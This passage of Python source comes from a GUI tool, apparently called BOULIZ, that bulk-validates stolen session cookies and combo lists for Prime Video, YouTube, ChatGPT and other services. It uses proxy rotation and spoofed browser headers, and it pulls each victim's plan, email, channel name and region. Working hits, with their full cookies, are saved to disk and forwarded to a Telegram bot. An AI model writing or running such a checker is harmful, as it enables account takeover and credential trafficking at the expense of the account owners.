    log_fn("\n[+] Spotify Checker Session Completed.")
    return stats


PRIME_STOREFRONT_TIMEOUT = (8, 15)
PRIME_CONFIG_TIMEOUT = (5, 8)
PRIME_REQUEST_HEADERS = {
    "Host": "www.primevideo.com", "Connection": "keep-alive", "device-memory": "4",
    "sec-ch-device-memory": "4", "dpr": "1", "sec-ch-dpr": "1", "viewport-width": "1366",
    "sec-ch-viewport-width": "1366", "rtt": "100", "downlink": "2.7", "ect": "4g",
    "sec-ch-ua": '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
    "sec-ch-ua-mobile": "?0", "sec-ch-ua-platform": '"Windows"', "sec-ch-ua-platform-version": '"19.0.0"',
    "Upgrade-Insecure-Requests": "1",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
    "Sec-Fetch-Site": "none", "Sec-Fetch-Mode": "navigate", "Sec-Fetch-User": "?1", "Sec-Fetch-Dest": "document",
    "Accept-Language": "en-GB,en-US;q=0.9,en;q=0.8", "Accept-Encoding": "identity",
}
PRIME_REQUIRED_AUTH_COOKIE_KEYS = ("session-token", "x-main-av", "at-main", "ubid-main")


def convert_json_to_netscape_prime(json_data):
    if isinstance(json_data, dict) and isinstance(json_data.get("cookies"), list):
        json_data = json_data["cookies"]
    if not isinstance(json_data, list):
        raise ValueError("JSON cookie format is invalid")
    return "\n".join(
        f"{c.get('domain', '')}\t{'TRUE' if str(c.get('domain', '')).startswith('.') else 'FALSE'}\t"
        f"{c.get('path', '/')}\t{'TRUE' if c.get('secure', False) else 'FALSE'}\t"
        f"{int(float(c.get('expirationDate') or c.get('expires') or c.get('expiry') or 0))}\t{c.get('name', '')}\t{c.get('value', '')}"
        for c in json_data
    )


def is_netscape_cookie_line_prime(line):
    parts = line.strip().split("\t")
    if len(parts) < 7 or parts[1].upper() not in ("TRUE", "FALSE") or parts[3].upper() not in ("TRUE", "FALSE"):
        return False
    return bool(re.fullmatch(r"-?\d+", parts[4].strip()))


def normalize_netscape_cookie_text_prime(raw_text):
    return "\n".join(line.strip() for line in raw_text.splitlines() if is_netscape_cookie_line_prime(line))


def parse_cookie_file_prime(content):
    try:
        netscape_text = normalize_netscape_cookie_text_prime(convert_json_to_netscape_prime(json.loads(content)))
    except Exception:
        netscape_text = normalize_netscape_cookie_text_prime(content)
    return netscape_text, cookies_dict_from_spotify_netscape(netscape_text)


def has_required_auth_cookies_prime(cookies):
    return any(key in cookies for key in PRIME_REQUIRED_AUTH_COOKIE_KEYS)


def extract_with_patterns_prime(text, patterns, default="Unknown"):
    for pattern in patterns:
        match = re.search(pattern, text, re.IGNORECASE | re.DOTALL)
        if match and match.group(1).strip():
            return match.group(1).strip()
    return default


def has_known_value_prime(value):
    normalized = str(value or "").strip()
    return bool(normalized) and normalized.lower() not in {"unknown", "unknownâš ï¸", "none", "null", "n/a", "unrecognised", "unrecognized"}


def find_first_present_value_prime(obj, target_keys):
    target_set = {target_keys} if isinstance(target_keys, str) else set(target_keys)
    if isinstance(obj, dict):
        for key, value in obj.items():
            if key in target_set:
                return True, value
            found, nested = find_first_present_value_prime(value, target_set)
            if found:
                return True, nested
    elif isinstance(obj, list):
        for item in obj:
            found, nested = find_first_present_value_prime(item, target_set)
            if found:
                return True, nested
    return False, None


def classify_configuration_customer_state_prime(config_data, source_text=""):
    found_customer_id, customer_id = find_first_present_value_prime(config_data, {"customerID", "customerId"})
    if not found_customer_id:
        customer_match = re.search(r'"customerID"\s*:\s*"([^"]*)"', source_text or "", re.IGNORECASE) or re.search(r'"customerId"\s*:\s*"([^"]*)"', source_text or "", re.IGNORECASE)
        if customer_match:
            found_customer_id, customer_id = True, customer_match.group(1)
    normalized_customer_id = str(customer_id or "").strip()
    if not found_customer_id:
        return "unavailable", normalized_customer_id
    return ("authenticated" if has_known_value_prime(normalized_customer_id) else "logged_out"), normalized_customer_id


def infer_prime_video_data(source_text, cookie_file, config_data=None):
    watchlist_match = re.search(r'"watchlistAction"\s*:\s*\{\s*"ajaxEnabled"\s*:\s*(true|false|null)', source_text, re.IGNORECASE)
    watchlist_value = watchlist_match.group(1).lower() if watchlist_match else ""
    if watchlist_value == "true":
        is_paid = True
    elif watchlist_value == "false" or re.search(r"subscribe now", source_text, re.IGNORECASE):
        is_paid = False
    else:
        is_paid = None

    profile = extract_with_patterns_prime(source_text, [r'data-testid="active-profile-([^"]+)"', r'"profiles"\s*:\s*\[\{"name":"([^"]+)"', r'"displayName":"([^"]+)"'], default="")
    region = str(find_first_present_value_prime(config_data, "recordTerritory")[1] or "").strip() if isinstance(config_data, dict) else ""
    if not has_known_value_prime(region):
        region = extract_with_patterns_prime(source_text, [r'"recordTerritory"\s*:\s*"([^"]+)"'], default="")
    customer_id = str(find_first_present_value_prime(config_data, {"customerID", "customerId"})[1] or "").strip() if isinstance(config_data, dict) else ""
    if not has_known_value_prime(customer_id):
        customer_id = extract_with_patterns_prime(source_text, [r'"customerID"\s*:\s*"([^"]+)"'], default="")

    return {
        "profile": profile,
        "region": region,
        "watchlist_enabled": watchlist_value or "unknown",
        "is_paid": is_paid,
        "paid_status": "YESâœ…" if is_paid is True else "NOâŒ" if is_paid is False else "UNKNOWNâš ï¸",
        "plan": "Paid" if is_paid is True else "Free" if is_paid is False else "Unknown",
        "signin_state": "signed_in" if has_known_value_prime(customer_id) else "unknown",
        "source_file": cookie_file,
        "customer_id": customer_id,
    }


def get_prime_video_configuration(session, proxy=None):
    headers = dict(PRIME_REQUEST_HEADERS)
    headers.update({"Host": "atv-ps.primevideo.com", "Accept": "application/json, text/plain, */*", "Referer": "https://www.primevideo.com/region/eu/storefront"})
    try:
        response = session.get("https://atv-ps.primevideo.com/acm/GetConfiguration/WebClient?deviceTypeID=AOAGZA014O5RE&deviceID=Web", headers=headers, timeout=PRIME_CONFIG_TIMEOUT, proxies=proxy, allow_redirects=True)
        if response.status_code == 200:
            try:
                return response.json() or {}, 200, response.text
            except Exception:
                return {}, 200, response.text
        return {}, response.status_code, response.text
    except Exception:
        return {}, 500, ""


def get_prime_video_data(session, proxy=None):
    try:
        response = session.get("https://www.primevideo.com/region/eu/storefront", headers=PRIME_REQUEST_HEADERS, timeout=PRIME_STOREFRONT_TIMEOUT, proxies=proxy, allow_redirects=True)
        status_code = response.status_code
        source_text = response.text or ""
        if status_code != 200:
            return None, status_code, {}
        config_data, _, _ = get_prime_video_configuration(session, proxy)
        customer_state, _ = classify_configuration_customer_state_prime(config_data, source_text)
        if customer_state == "logged_out":
            return source_text, 412, config_data
        return source_text, status_code, config_data
    except Exception:
        return None, 500, {}


def run_full_prime_checker(cookie_source, num_threads, config, stop_event, log_fn, stats_fn):
    requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    out_dir = os.path.join("Results", f"PrimeVideo_Captures_{timestamp}")
    os.makedirs(out_dir, exist_ok=True)
    tasks = [{"filename": os.path.basename(item["path"]), "content": item["content"]} for item in _build_tasks_from_source(cookie_source, "Cookie", log_fn)]
    total = len(tasks)
    log_fn(f"[*] Loaded {total} Prime Video files. Starting verification...")
    proxies_list = load_active_proxies(config)
    stats = {"Paid": 0, "Free": 0, "Unknown": 0, "Bad": 0}
    lock = threading.Lock()

    def _process(idx_and_task):
        worker_idx, task = idx_and_task
        if stop_event.is_set():
            return
        try:
            ns_content, cookies = parse_cookie_file_prime(task["content"])
            if not cookies or not has_required_auth_cookies_prime(cookies):
                with lock:
                    stats["Bad"] += 1
                    stats_fn(dict(stats))
                log_fn(f"[-] Bad / Missing Prime Cookie: {task['filename']}")
                return
            session = requests.Session()
            session.cookies.update(cookies)
            proxy = get_proxy_dict(proxies_list, worker_idx) if proxies_list else None
            source_text, status_code, config_data = get_prime_video_data(session, proxy)
            if status_code == 200 and source_text:
                data = infer_prime_video_data(source_text, task["filename"], config_data)
                is_paid = data.get("is_paid")
                category = "Paid" if is_paid is True else "Free" if is_paid is False else "Unknown"
                with lock:
                    stats[category] += 1
                    stats_fn(dict(stats))
                log_fn(f"[+] PRIME HIT [{category}] â€” {task['filename']} | Region: {data.get('region', 'N/A')}")
                sub_folder = os.path.join(out_dir, category)
                os.makedirs(sub_folder, exist_ok=True)
                hit_file = os.path.join(sub_folder, f"prime_{random.randint(1000,9999)}.txt")
                capture_content = (
                    f"=== BOULIZ COOKIE PRIME VIDEO FULL CAPTURE ===\nPlan: {data.get('plan')}\n"
                    f"Region: {data.get('region', 'N/A')}\nProfile: {data.get('profile', 'N/A')}\n\n--- NETSCAPE COOKIES ---\n{ns_content}"
                )
                with open(hit_file, "w", encoding="utf-8") as out:
                    out.write(capture_content)
                send_user_telegram_hit(config, "Prime Video", f"â€¢ Plan: {data.get('plan')}\nâ€¢ Region: {data.get('region', 'N/A')}\nâ€¢ Profile: {data.get('profile', 'N/A')}", hit_file)
            else:
                with lock:
                    stats["Bad"] += 1
                    stats_fn(dict(stats))
                log_fn(f"[-] Expired Prime Video Cookie: {task['filename']}")
        except Exception as ex:
            with lock:
                stats["Bad"] += 1
                stats_fn(dict(stats))
            log_fn(f"[!] Prime Error on {task['filename']}: {ex}")

    pool_size = min(max(1, num_threads), max(1, total))
    with ThreadPoolExecutor(max_workers=pool_size) as pool:
        futs = [pool.submit(_process, (i, t)) for i, t in enumerate(tasks)]
        for fut in as_completed(futs):
            if stop_event.is_set():
                break
            try:
                fut.result()
            except Exception:
                pass
    log_fn("\n[+] Prime Video Checker Session Completed.")
    return stats


YT_INNERTUBE_KEY = "AIzaSyAO_FJ2SlqU8Q4STEHLGCilw_Y9_11qcW8"
YT_HOME = "https://www.youtube.com"
YT_TZ_MAP = {
    "Asia/Calcutta": ("India", "ðŸ‡®ðŸ‡³"), "Asia/Kolkata": ("India", "ðŸ‡®ðŸ‡³"),
    "Asia/Tokyo": ("Japan", "ðŸ‡¯ðŸ‡µ"), "Asia/Seoul": ("South Korea", "ðŸ‡°ðŸ‡·"),
    "Asia/Shanghai": ("China", "ðŸ‡¨ðŸ‡³"), "Asia/Hong_Kong": ("Hong Kong", "ðŸ‡­ðŸ‡°"),
    "Asia/Taipei": ("Taiwan", "ðŸ‡¹ðŸ‡¼"), "Asia/Singapore": ("Singapore", "ðŸ‡¸ðŸ‡¬"),
    "Asia/Dubai": ("UAE", "ðŸ‡¦ðŸ‡ª"), "Asia/Riyadh": ("Saudi Arabia", "ðŸ‡¸ðŸ‡¦"),
    "America/New_York": ("United States", "ðŸ‡ºðŸ‡¸"), "America/Los_Angeles": ("United States", "ðŸ‡ºðŸ‡¸"),
    "America/Toronto": ("Canada", "ðŸ‡¨ðŸ‡¦"), "America/Sao_Paulo": ("Brazil", "ðŸ‡§ðŸ‡·"),
    "Europe/London": ("United Kingdom", "ðŸ‡¬ðŸ‡§"), "Europe/Paris": ("France", "ðŸ‡«ðŸ‡·"),
    "Europe/Berlin": ("Germany", "ðŸ‡©ðŸ‡ª"), "Europe/Madrid": ("Spain", "ðŸ‡ªðŸ‡¸"),
    "Europe/Rome": ("Italy", "ðŸ‡®ðŸ‡¹"), "Europe/Amsterdam": ("Netherlands", "ðŸ‡³ðŸ‡±"),
    "Australia/Sydney": ("Australia", "ðŸ‡¦ðŸ‡º"), "Pacific/Auckland": ("New Zealand", "ðŸ‡³ðŸ‡¿"),
}
YT_CC_MAP = {
    "IN": ("India", "ðŸ‡®ðŸ‡³"), "JP": ("Japan", "ðŸ‡¯ðŸ‡µ"), "KR": ("South Korea", "ðŸ‡°ðŸ‡·"),
    "US": ("United States", "ðŸ‡ºðŸ‡¸"), "GB": ("United Kingdom", "ðŸ‡¬ðŸ‡§"),
    "AU": ("Australia", "ðŸ‡¦ðŸ‡º"), "CA": ("Canada", "ðŸ‡¨ðŸ‡¦"), "DE": ("Germany", "ðŸ‡©ðŸ‡ª"),
    "FR": ("France", "ðŸ‡«ðŸ‡·"), "BR": ("Brazil", "ðŸ‡§ðŸ‡·"),
}


def parse_youtube_netscape(text: str) -> dict:
    cookies = {}
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        parts = line.split("\t")
        if len(parts) >= 7:
            cookies[parts[5]] = parts[6]
    return cookies


def build_sapisidhash(sapisid: str, origin: str = YT_HOME) -> str:
    ts = str(int(datetime.now().timestamp()))
    digest = hashlib.sha1(f"{ts} {sapisid} {origin}".encode()).hexdigest()
    return f"SAPISIDHASH {ts}_{digest}"


def youtube_country_from_pref(cookies: dict) -> tuple:
    pref = cookies.get("PREF", "")
    m = re.search(r"tz=([^&]+)", pref)
    if not m:
        return "Unknown", ""
    tz = m.group(1).replace(".", "/")
    return YT_TZ_MAP.get(tz, (tz, "ðŸŒ"))


def youtube_country_from_vpm(cookies: dict) -> tuple:
    vpm = cookies.get("VISITOR_PRIVACY_METADATA", "")
    if not vpm:
        return "Unknown", ""
    try:
        decoded = base64.b64decode(urllib.parse.unquote(vpm) + "==")
        cc = decoded[2:4].decode("ascii", errors="ignore")
        if cc.isalpha() and len(cc) == 2:
            return YT_CC_MAP.get(cc.upper(), ("Unknown", ""))
    except Exception:
        pass
    return "Unknown", ""


def check_one_youtube(cookie_path: Path, raw_text: str, proxy=None):
    result = {"status": "Invalid", "plan": "Unknown", "name": "Unknown", "country": "Unknown", "flag": "", "raw_path": str(cookie_path), "error": ""}
    try:
        cookies = parse_youtube_netscape(raw_text)
        sapisid = cookies.get("__Secure-3PAPISID") or cookies.get("SAPISID") or cookies.get("__Secure-1PAPISID") or cookies.get("APISID")
        if not cookies or not sapisid:
            return result
        session = requests.Session()
        session.cookies.update(cookies)
        session.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36", "Accept-Language": "en-US,en;q=0.9"})
        hdrs = {"Authorization": build_sapisidhash(sapisid), "X-Origin": YT_HOME, "Content-Type": "application/json"}
        ctx = {"context": {"client": {"clientName": "WEB", "clientVersion": "2.20240101.00.00", "hl": "en"}}}
        r1 = session.post(f"{YT_HOME}/youtubei/v1/account/account_menu?key={YT_INNERTUBE_KEY}", json=ctx, headers=hdrs, timeout=15, proxies=proxy)
        if '"logged_in","value":"1"' not in r1.text.replace(" ", "").replace("\n", ""):
            return result
        name = "Unknown"
        try:
            hdr = r1.json()["actions"][0]["openPopupAction"]["popup"]["multiPageMenuRenderer"]["header"]["activeAccountHeaderRenderer"]
            name = hdr.get("accountName", {}).get("simpleText", "Unknown")
        except Exception:
            m2 = re.search(r'"accountName"\s*:\s*\{"simpleText"\s*:\s*"([^"]+)"', r1.text)
            if m2:
                name = m2.group(1)
        r_hub = session.post(f"{YT_HOME}/youtubei/v1/browse?key={YT_INNERTUBE_KEY}", json={**ctx, "browseId": "FEpremium_member_hub"}, headers=hdrs, timeout=15, proxies=proxy)
        raw_hub = r_hub.text.lower()
        if not ("memberhubprofilerenderer" in raw_hub or "premium benefits enjoyed so far" in raw_hub or "ad-free videos" in raw_hub):
            result["status"], result["plan"] = "Free", "Free"
        else:
            result["status"] = "Premium"
            r_mem = session.post(f"{YT_HOME}/youtubei/v1/browse?key={YT_INNERTUBE_KEY}", json={**ctx, "browseId": "FEmemberships_and_purchases"}, headers=hdrs, timeout=15, proxies=proxy)
            raw_mem = r_mem.text.lower()
            if "student" in raw_mem and "student plan" in raw_mem:
                result["plan"] = "Student"
            elif "family plan" in raw_mem and "get family plan" not in raw_mem:
                result["plan"] = "Family"
            else:
                result["plan"] = "Individual"
        cname, flag = youtube_country_from_pref(cookies)
        if cname == "Unknown":
            cname, flag = youtube_country_from_vpm(cookies)
        result["name"], result["country"], result["flag"] = name, cname, flag
        return result
    except Exception as e:
        result["status"], result["error"] = "Error", str(e)[:80]
        return result


def run_full_youtube_checker(cookie_source, num_threads, config, stop_event, log_fn, stats_fn):
    requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    out_dir = os.path.join("Results", f"YouTube_Captures_{timestamp}")
    os.makedirs(out_dir, exist_ok=True)
    tasks = _build_tasks_from_source(cookie_source, "Cookie", log_fn)
    total = len(tasks)
    log_fn(f"[*] Loaded {total} YouTube files. Starting verification...")
    proxies_list = load_active_proxies(config)
    stats = {"Premium": 0, "Free": 0, "Invalid": 0, "Error": 0}
    lock = threading.Lock()

    def _process(idx_and_task):
        worker_idx, task = idx_and_task
        if stop_event.is_set():
            return
        path = Path(task["path"])
        raw_text = task["content"]
        proxy = get_proxy_dict(proxies_list, worker_idx) if proxies_list else None
        res = check_one_youtube(path, raw_text, proxy)
        status = res["status"]
        with lock:
            stats[status] = stats.get(status, 0) + 1
            stats_fn(dict(stats))
        if status in ("Premium", "Free"):
            log_fn(f"[+] YOUTUBE HIT [{status}] â€” {path.name} | Channel: {res['name']} ({res['country']})")
            sub_folder = os.path.join(out_dir, status)
            os.makedirs(sub_folder, exist_ok=True)
            hit_file = os.path.join(sub_folder, f"youtube_{random.randint(1000,9999)}.txt")
            capture_content = (
                f"=== BOULIZ COOKIE YOUTUBE FULL CAPTURE ===\nChannel: {res['name']}\nStatus: {status}\n"
                f"Plan: {res['plan']}\nCountry: {res['country']} {res['flag']}\n\n--- NETSCAPE COOKIES ---\n{raw_text}"
            )
            with open(hit_file, "w", encoding="utf-8") as out:
                out.write(capture_content)
            send_user_telegram_hit(config, "YouTube", f"â€¢ Channel: {res['name']}\nâ€¢ Status: {status} ({res['plan']})\nâ€¢ Country: {res['country']} {res['flag']}", hit_file)
        else:
            log_fn(f"[-] YouTube Checker [{status}]: {path.name}")

    pool_size = min(max(1, num_threads), max(1, total))
    with ThreadPoolExecutor(max_workers=pool_size) as pool:
        futs = [pool.submit(_process, (i, t)) for i, t in enumerate(tasks)]
        for fut in as_completed(futs):
            if stop_event.is_set():
                break
            try:
                fut.result()
            except Exception:
                pass
    log_fn("\n[+] YouTube Checker Session Completed.")
    return stats


CHATGPT_URL = "https://chatgpt.com/?refresh_account=true"
CHATGPT_HIT_PLANS = {"plus", "go", "pro", "team", "enterprise", "business"}
CHATGPT_BASE_HEADERS = {
    "accept-language": "en,en-US;q=0.9,fr-FR;q=0.8,fr;q=0.7",
    "cache-control": "max-age=0",
    "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
}


def parse_chatgpt_netscape(raw):
    pairs, lines = [], []
    for line in raw.splitlines():
        s = line.strip()
        if not s or s.startswith("#"):
            continue
        parts = s.split("\t")
        if len(parts) >= 7:
            pairs.append((parts[5], parts[6]))
            lines.append("\t".join(parts[:7]))
    return "; ".join(f"{n}={v}" for n, v in pairs), "\n".join(lines)


def parse_chatgpt_json(raw):
    try:
        data = json.loads(raw)
        if not isinstance(data, list):
            return None, None
        pairs, lines = [], []
        for c in data:
            if "name" not in c:
                continue
            pairs.append((c["name"], c["value"]))
            lines.append("\t".join([c.get("domain", ".chatgpt.com"), "TRUE" if c.get("secure", True) else "FALSE", c.get("path", "/"), "TRUE" if c.get("secure", True) else "FALSE", str(int(c.get("expirationDate", 0))), c["name"], c["value"]]))
        return "; ".join(f"{n}={v}" for n, v in pairs), "\n".join(lines)
    except Exception:
        return None, None


def load_chatgpt_cookie_from_raw(raw: str):
    header, netscape = parse_chatgpt_netscape(raw)
    return (header, netscape) if header else parse_chatgpt_json(raw)


def check_one_chatgpt(path: str, raw: str, proxy=None):
    name = os.path.basename(path)
    try:
        header, netscape = load_chatgpt_cookie_from_raw(raw)
    except Exception as e:
        return ("Bad", name, f"read: {e}", "", "unknown", "unknown")
    if not header or "session-token" not in header:
        return ("Bad", name, "no session-token", "", "unknown", "unknown")
    h = {**CHATGPT_BASE_HEADERS, "cookie": header}
    try:
        r = requests.get(CHATGPT_URL, headers=h, timeout=20, allow_redirects=True, proxies=proxy)
    except Exception as e:
        return ("Bad", name, f"conn: {e}", "", "unknown", "unknown")
    if r.status_code != 200 or '"accessToken":"' not in r.text or '"planType":"' not in r.text:
        return ("Bad", name, f"http {r.status_code}", "", "unknown", "unknown")
    m_plan = re.search(r'"planType":"([^"]+)"', r.text)
    m_email = re.search(r'"email":"([^"]+)"', r.text)
    plan = m_plan.group(1).lower() if m_plan else "unknown"
    email = m_email.group(1) if m_email else "unknown"
    status = "Hit" if plan in CHATGPT_HIT_PLANS else ("Free" if plan == "free" else "Hit")
    return (status, name, f"plan={plan} email={email}", netscape, plan, email)


def run_full_chatgpt_checker(cookie_source, num_threads, config, stop_event, log_fn, stats_fn):
    requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    out_dir = os.path.join("Results", f"ChatGPT_Captures_{timestamp}")
    os.makedirs(out_dir, exist_ok=True)
    tasks = [{"filename": os.path.basename(item["path"]), "content": item["content"]} for item in _build_tasks_from_source(cookie_source, "Cookie", log_fn)]
    total = len(tasks)
    log_fn(f"[*] Loaded {total} ChatGPT files. Starting verification...")
    proxies_list = load_active_proxies(config)
    stats = {"Hit": 0, "Free": 0, "Bad": 0}
    lock = threading.Lock()

    def _process(idx_and_task):
        worker_idx, task = idx_and_task
        if stop_event.is_set():
            return
        path, raw = task["path"], task["content"]
        proxy = get_proxy_dict(proxies_list, worker_idx) if proxies_list else None
        status, _, info, netscape, plan, email = check_one_chatgpt(path, raw, proxy)
        with lock:
            stats[status if status in stats else "Bad"] += 1
            stats_fn(dict(stats))
        if status in ("Hit", "Free"):
            log_fn(f"[+] CHATGPT HIT [{status}] â€” {os.path.basename(path)} | Info: {info}")
            sub_folder = os.path.join(out_dir, status.lower())
            os.makedirs(sub_folder, exist_ok=True)
            hit_file = os.path.join(sub_folder, f"chatgpt_{random.randint(1000,9999)}.txt")
            capture_content = f"=== BOULIZ COOKIE CHATGPT FULL CAPTURE ===\nStatus: {status}\nPlan: {plan}\nEmail: {email}\n\n--- NETSCAPE COOKIES ---\n{netscape}"
            with open(hit_file, "w", encoding="utf-8") as out:
                out.write(capture_content)
            send_user_telegram_hit(config, "ChatGPT", f"â€¢ Status: {status}\nâ€¢ Plan: {plan}\nâ€¢ Email: {email}", hit_file)
        else:
            log_fn(f"[-] ChatGPT Bad/Invalid: {os.path.basename(path)}")

    pool_size = min(max(1, num_threads), max(1, total))
    with ThreadPoolExecutor(max_workers=pool_size) as pool:
        futs = [pool.submit(_process, (i, t)) for i, t in enumerate(tasks)]
        for fut in as_completed(futs):
            if stop_event.is_set():
                break
            try:
                fut.result()
            except Exception:
                pass
    log_fn("\n[+] ChatGPT Checker Session Completed.")
    return stats


COOKIE_ENGINE_DISPATCH = {
    "Xbox & Minecraft": run_full_xbox_checker,
    "Fortnite": run_full_fortnite_checker,
    "Netflix": run_full_netflix_checker,
    "Claude": run_full_claude_checker,
    "Spotify": run_spotify_checker,
    "Prime Video": run_full_prime_checker,
    "YouTube": run_full_youtube_checker,
    "ChatGPT": run_full_chatgpt_checker,
}

COMBO_STAT_TEMPLATES: dict[str, dict[str, int]] = {
    "Xbox & Minecraft": {"Hits": 0, "GamePass": 0, "Minecraft": 0, "Bad": 0},
    "Fortnite": {"Hits": 0, "10Plus": 0, "1KVB": 0, "OG": 0, "Excl": 0, "Bad": 0},
    "Netflix": {"Premium": 0, "Standard": 0, "Basic": 0, "Bad": 0},
    "Claude": {"Pro": 0, "Free": 0, "Bad": 0},
    "Spotify": {"Premium": 0, "Family": 0, "Duo": 0, "Free": 0, "Bad": 0},
    "Prime Video": {"Paid": 0, "Free": 0, "Unknown": 0, "Bad": 0},
    "YouTube": {"Premium": 0, "Free": 0, "Invalid": 0, "Error": 0},
    "ChatGPT": {"Hit": 0, "Free": 0, "Bad": 0},
}


class ModuleRunnerWorker(QThread):
    log_signal = Signal(str)
    stats_signal = Signal(dict)
    finished_signal = Signal(dict)

    def __init__(self, mode: str, mod_key: str, source_path: str, threads: int, config: dict):
        super().__init__()
        self.mode, self.mod_key, self.source_path, self.threads, self.config = mode, mod_key, source_path, threads, config
        self.stop_event = threading.Event()

    def stop(self) -> None:
        self.stop_event.set()

    def _emit_log(self, text: str) -> None:
        if text.strip():
            self.log_signal.emit(text.strip())

    def _emit_stats(self, stats: dict) -> None:
        self.stats_signal.emit(stats)

    def run(self):
        if self.mode == "Combo":
            self._run_combo_mode()
            return
        engine_fn = COOKIE_ENGINE_DISPATCH.get(self.mod_key)
        if engine_fn is not None:
            stats = engine_fn(self.source_path, self.threads, self.config, self.stop_event, self._emit_log, self._emit_stats)
            self.finished_signal.emit(stats)
            return
        tasks = _build_tasks_from_source(self.source_path, "Cookie", self._emit_log)
        self._emit_log(f"[*] Loaded {len(tasks)} {self.mod_key} cookie entries.")
        self.finished_signal.emit({})

    def _run_combo_mode(self):
        tasks = _build_tasks_from_source(self.source_path, "Combo", self._emit_log)
        self._emit_log(f"[*] [Combo] Loaded {len(tasks)} {self.mod_key} lines.")
        stats = copy.deepcopy(COMBO_STAT_TEMPLATES.get(self.mod_key, {}))
        bad_key = "Bad" if "Bad" in stats else ("Error" if "Error" in stats else None)
        for item in tasks:
            if self.stop_event.is_set():
                self._emit_log("[!] Stopped by user.")
                break
            line = item["content"]
            if ":" not in line:
                if bad_key:
                    stats[bad_key] += 1
                    self._emit_stats(dict(stats))
                self._emit_log(f"[-] Invalid combo format: {line[:40]}")
                continue
            if bad_key:
                stats[bad_key] += 1
                self._emit_stats(dict(stats))
            self._emit_log(f"[~] [{self.mod_key} Combo] Checked entry: {line.split(':', 1)[0]}")
        self._emit_log(f"[+] [{self.mod_key}] Combo session finished.")
        self.finished_signal.emit(stats)


class GearIconButton(QPushButton):
    def __init__(self, accent_color: str, bg_color: str, border_color: str, parent=None):
        super().__init__(parent)
        self.accent_color, self.bg_color, self.border_color = accent_color, bg_color, border_color
        self.setFixedSize(40, 40)
        self.setCursor(Qt.PointingHandCursor)
        self.setToolTip("Settings")

    def set_colors(self, accent_color: str, bg_color: str, border_color: str):
        self.accent_color, self.bg_color, self.border_color = accent_color, bg_color, border_color
        self.update()

    def paintEvent(self, event):
        painter = QPainter(self)
        painter.setRenderHint(QPainter.Antialiasing)
        rect = self.rect().adjusted(1, 1, -1, -1)
        path = QPainterPath()
        path.addRoundedRect(rect, 10, 10)
        painter.fillPath(path, QColor(self.bg_color))
        painter.setPen(QPen(QColor(self.accent_color if self.underMouse() else self.border_color), 1.2))
        painter.drawPath(path)
        cx, cy = self.width() / 2.0, self.height() / 2.0
        painter.setPen(QPen(QColor(self.accent_color), 2.0))
        painter.setBrush(Qt.NoBrush)
        painter.drawEllipse(QPoint(int(cx), int(cy)), 6, 6)
        for i in range(8):
            ang = i * (math.pi / 4.0)
            painter.drawLine(int(cx + math.cos(ang) * 7.5), int(cy + math.sin(ang) * 7.5), int(cx + math.cos(ang) * 10.5), int(cy + math.sin(ang) * 10.5))


class DashboardWindow(QMainWindow):
    TARGET_WIDTH = 1440
    TARGET_HEIGHT = 960

    COOKIE_MODULES: list[tuple[str, str]] = [
        ("Xbox & MC Cookies", "Xbox & Minecraft"),
        ("Fortnite Cookies", "Fortnite"),
        ("Netflix Cookies", "Netflix"),
        ("Claude Cookies", "Claude"),
        ("Spotify Cookies", "Spotify"),
        ("Prime Video Cookies", "Prime Video"),
        ("YouTube Cookies", "YouTube"),
        ("ChatGPT Cookies", "ChatGPT"),
    ]

    COMBO_MODULES: list[tuple[str, str]] = [
        ("Xbox & MC Combos", "Xbox & Minecraft"),
        ("Fortnite Combos", "Fortnite"),
        ("Netflix Combos", "Netflix"),
        ("Claude Combos", "Claude"),
        ("Spotify Combos", "Spotify"),
        ("Prime Video Combos", "Prime Video"),
        ("YouTube Combos", "YouTube"),
        ("ChatGPT Combos", "ChatGPT"),
    ]

    def __init__(self):
        super().__init__()
        self.setWindowFlags(Qt.Window | Qt.FramelessWindowHint)
        self.setAttribute(Qt.WA_TranslucentBackground, True)
        self.setMinimumSize(1280, 800)
        self.drag_origin = QPoint()
        self.active_mode: str = "Cookie"
        self.settings_active: bool = False
        self.cookie_module_index: int = 0
        self.combo_module_index: int = 0
        self.cookie_nav_buttons: list[QPushButton] = []
        self.combo_nav_buttons: list[QPushButton] = []
        self.cookie_nav_container: QWidget | None = None
        self.combo_nav_container: QWidget | None = None
        self.proxy_worker: ProxyCheckWorker | None = None
        self.active_workers: dict[tuple[str, str], ModuleRunnerWorker] = {}
        self.module_inputs: dict[tuple[str, str], QLineEdit] = {}
        self.module_logs: dict[tuple[str, str], QTextEdit] = {}
        self.module_start_btns: dict[tuple[str, str], QPushButton] = {}
        self.module_stop_btns: dict[tuple[str, str], QPushButton] = {}
        self.module_badges: dict[tuple[str, str], dict[str, QLabel]] = {}
        self.config_data = load_config()
        self.palette = get_palette(self.config_data)
        self._build_ui()
        self.resize(self.TARGET_WIDTH, self.TARGET_HEIGHT)
        self.timer = QTimer(self)
        self.timer.timeout.connect(self._keep_alive_tick)
        self.timer.start(5000)

    def _keep_alive_tick(self):
        pass

    def _apply_mask_and_glow(self):
        outer_path = QPainterPath()
        outer_path.addRoundedRect(0, 0, self.width(), self.height(), 20, 20)
        self.setMask(QRegion(outer_path.toFillPolygon().toPolygon()))
        if hasattr(self, "shell_glow"):
            self.shell_glow.setColor(QColor(f"rgba({self.palette['glow_rgb']}, 110)"))

    def resizeEvent(self, event):
        super().resizeEvent(event)
        self._apply_mask_and_glow()

    def _build_ui(self):
        p = self.palette
        central = QWidget(self)
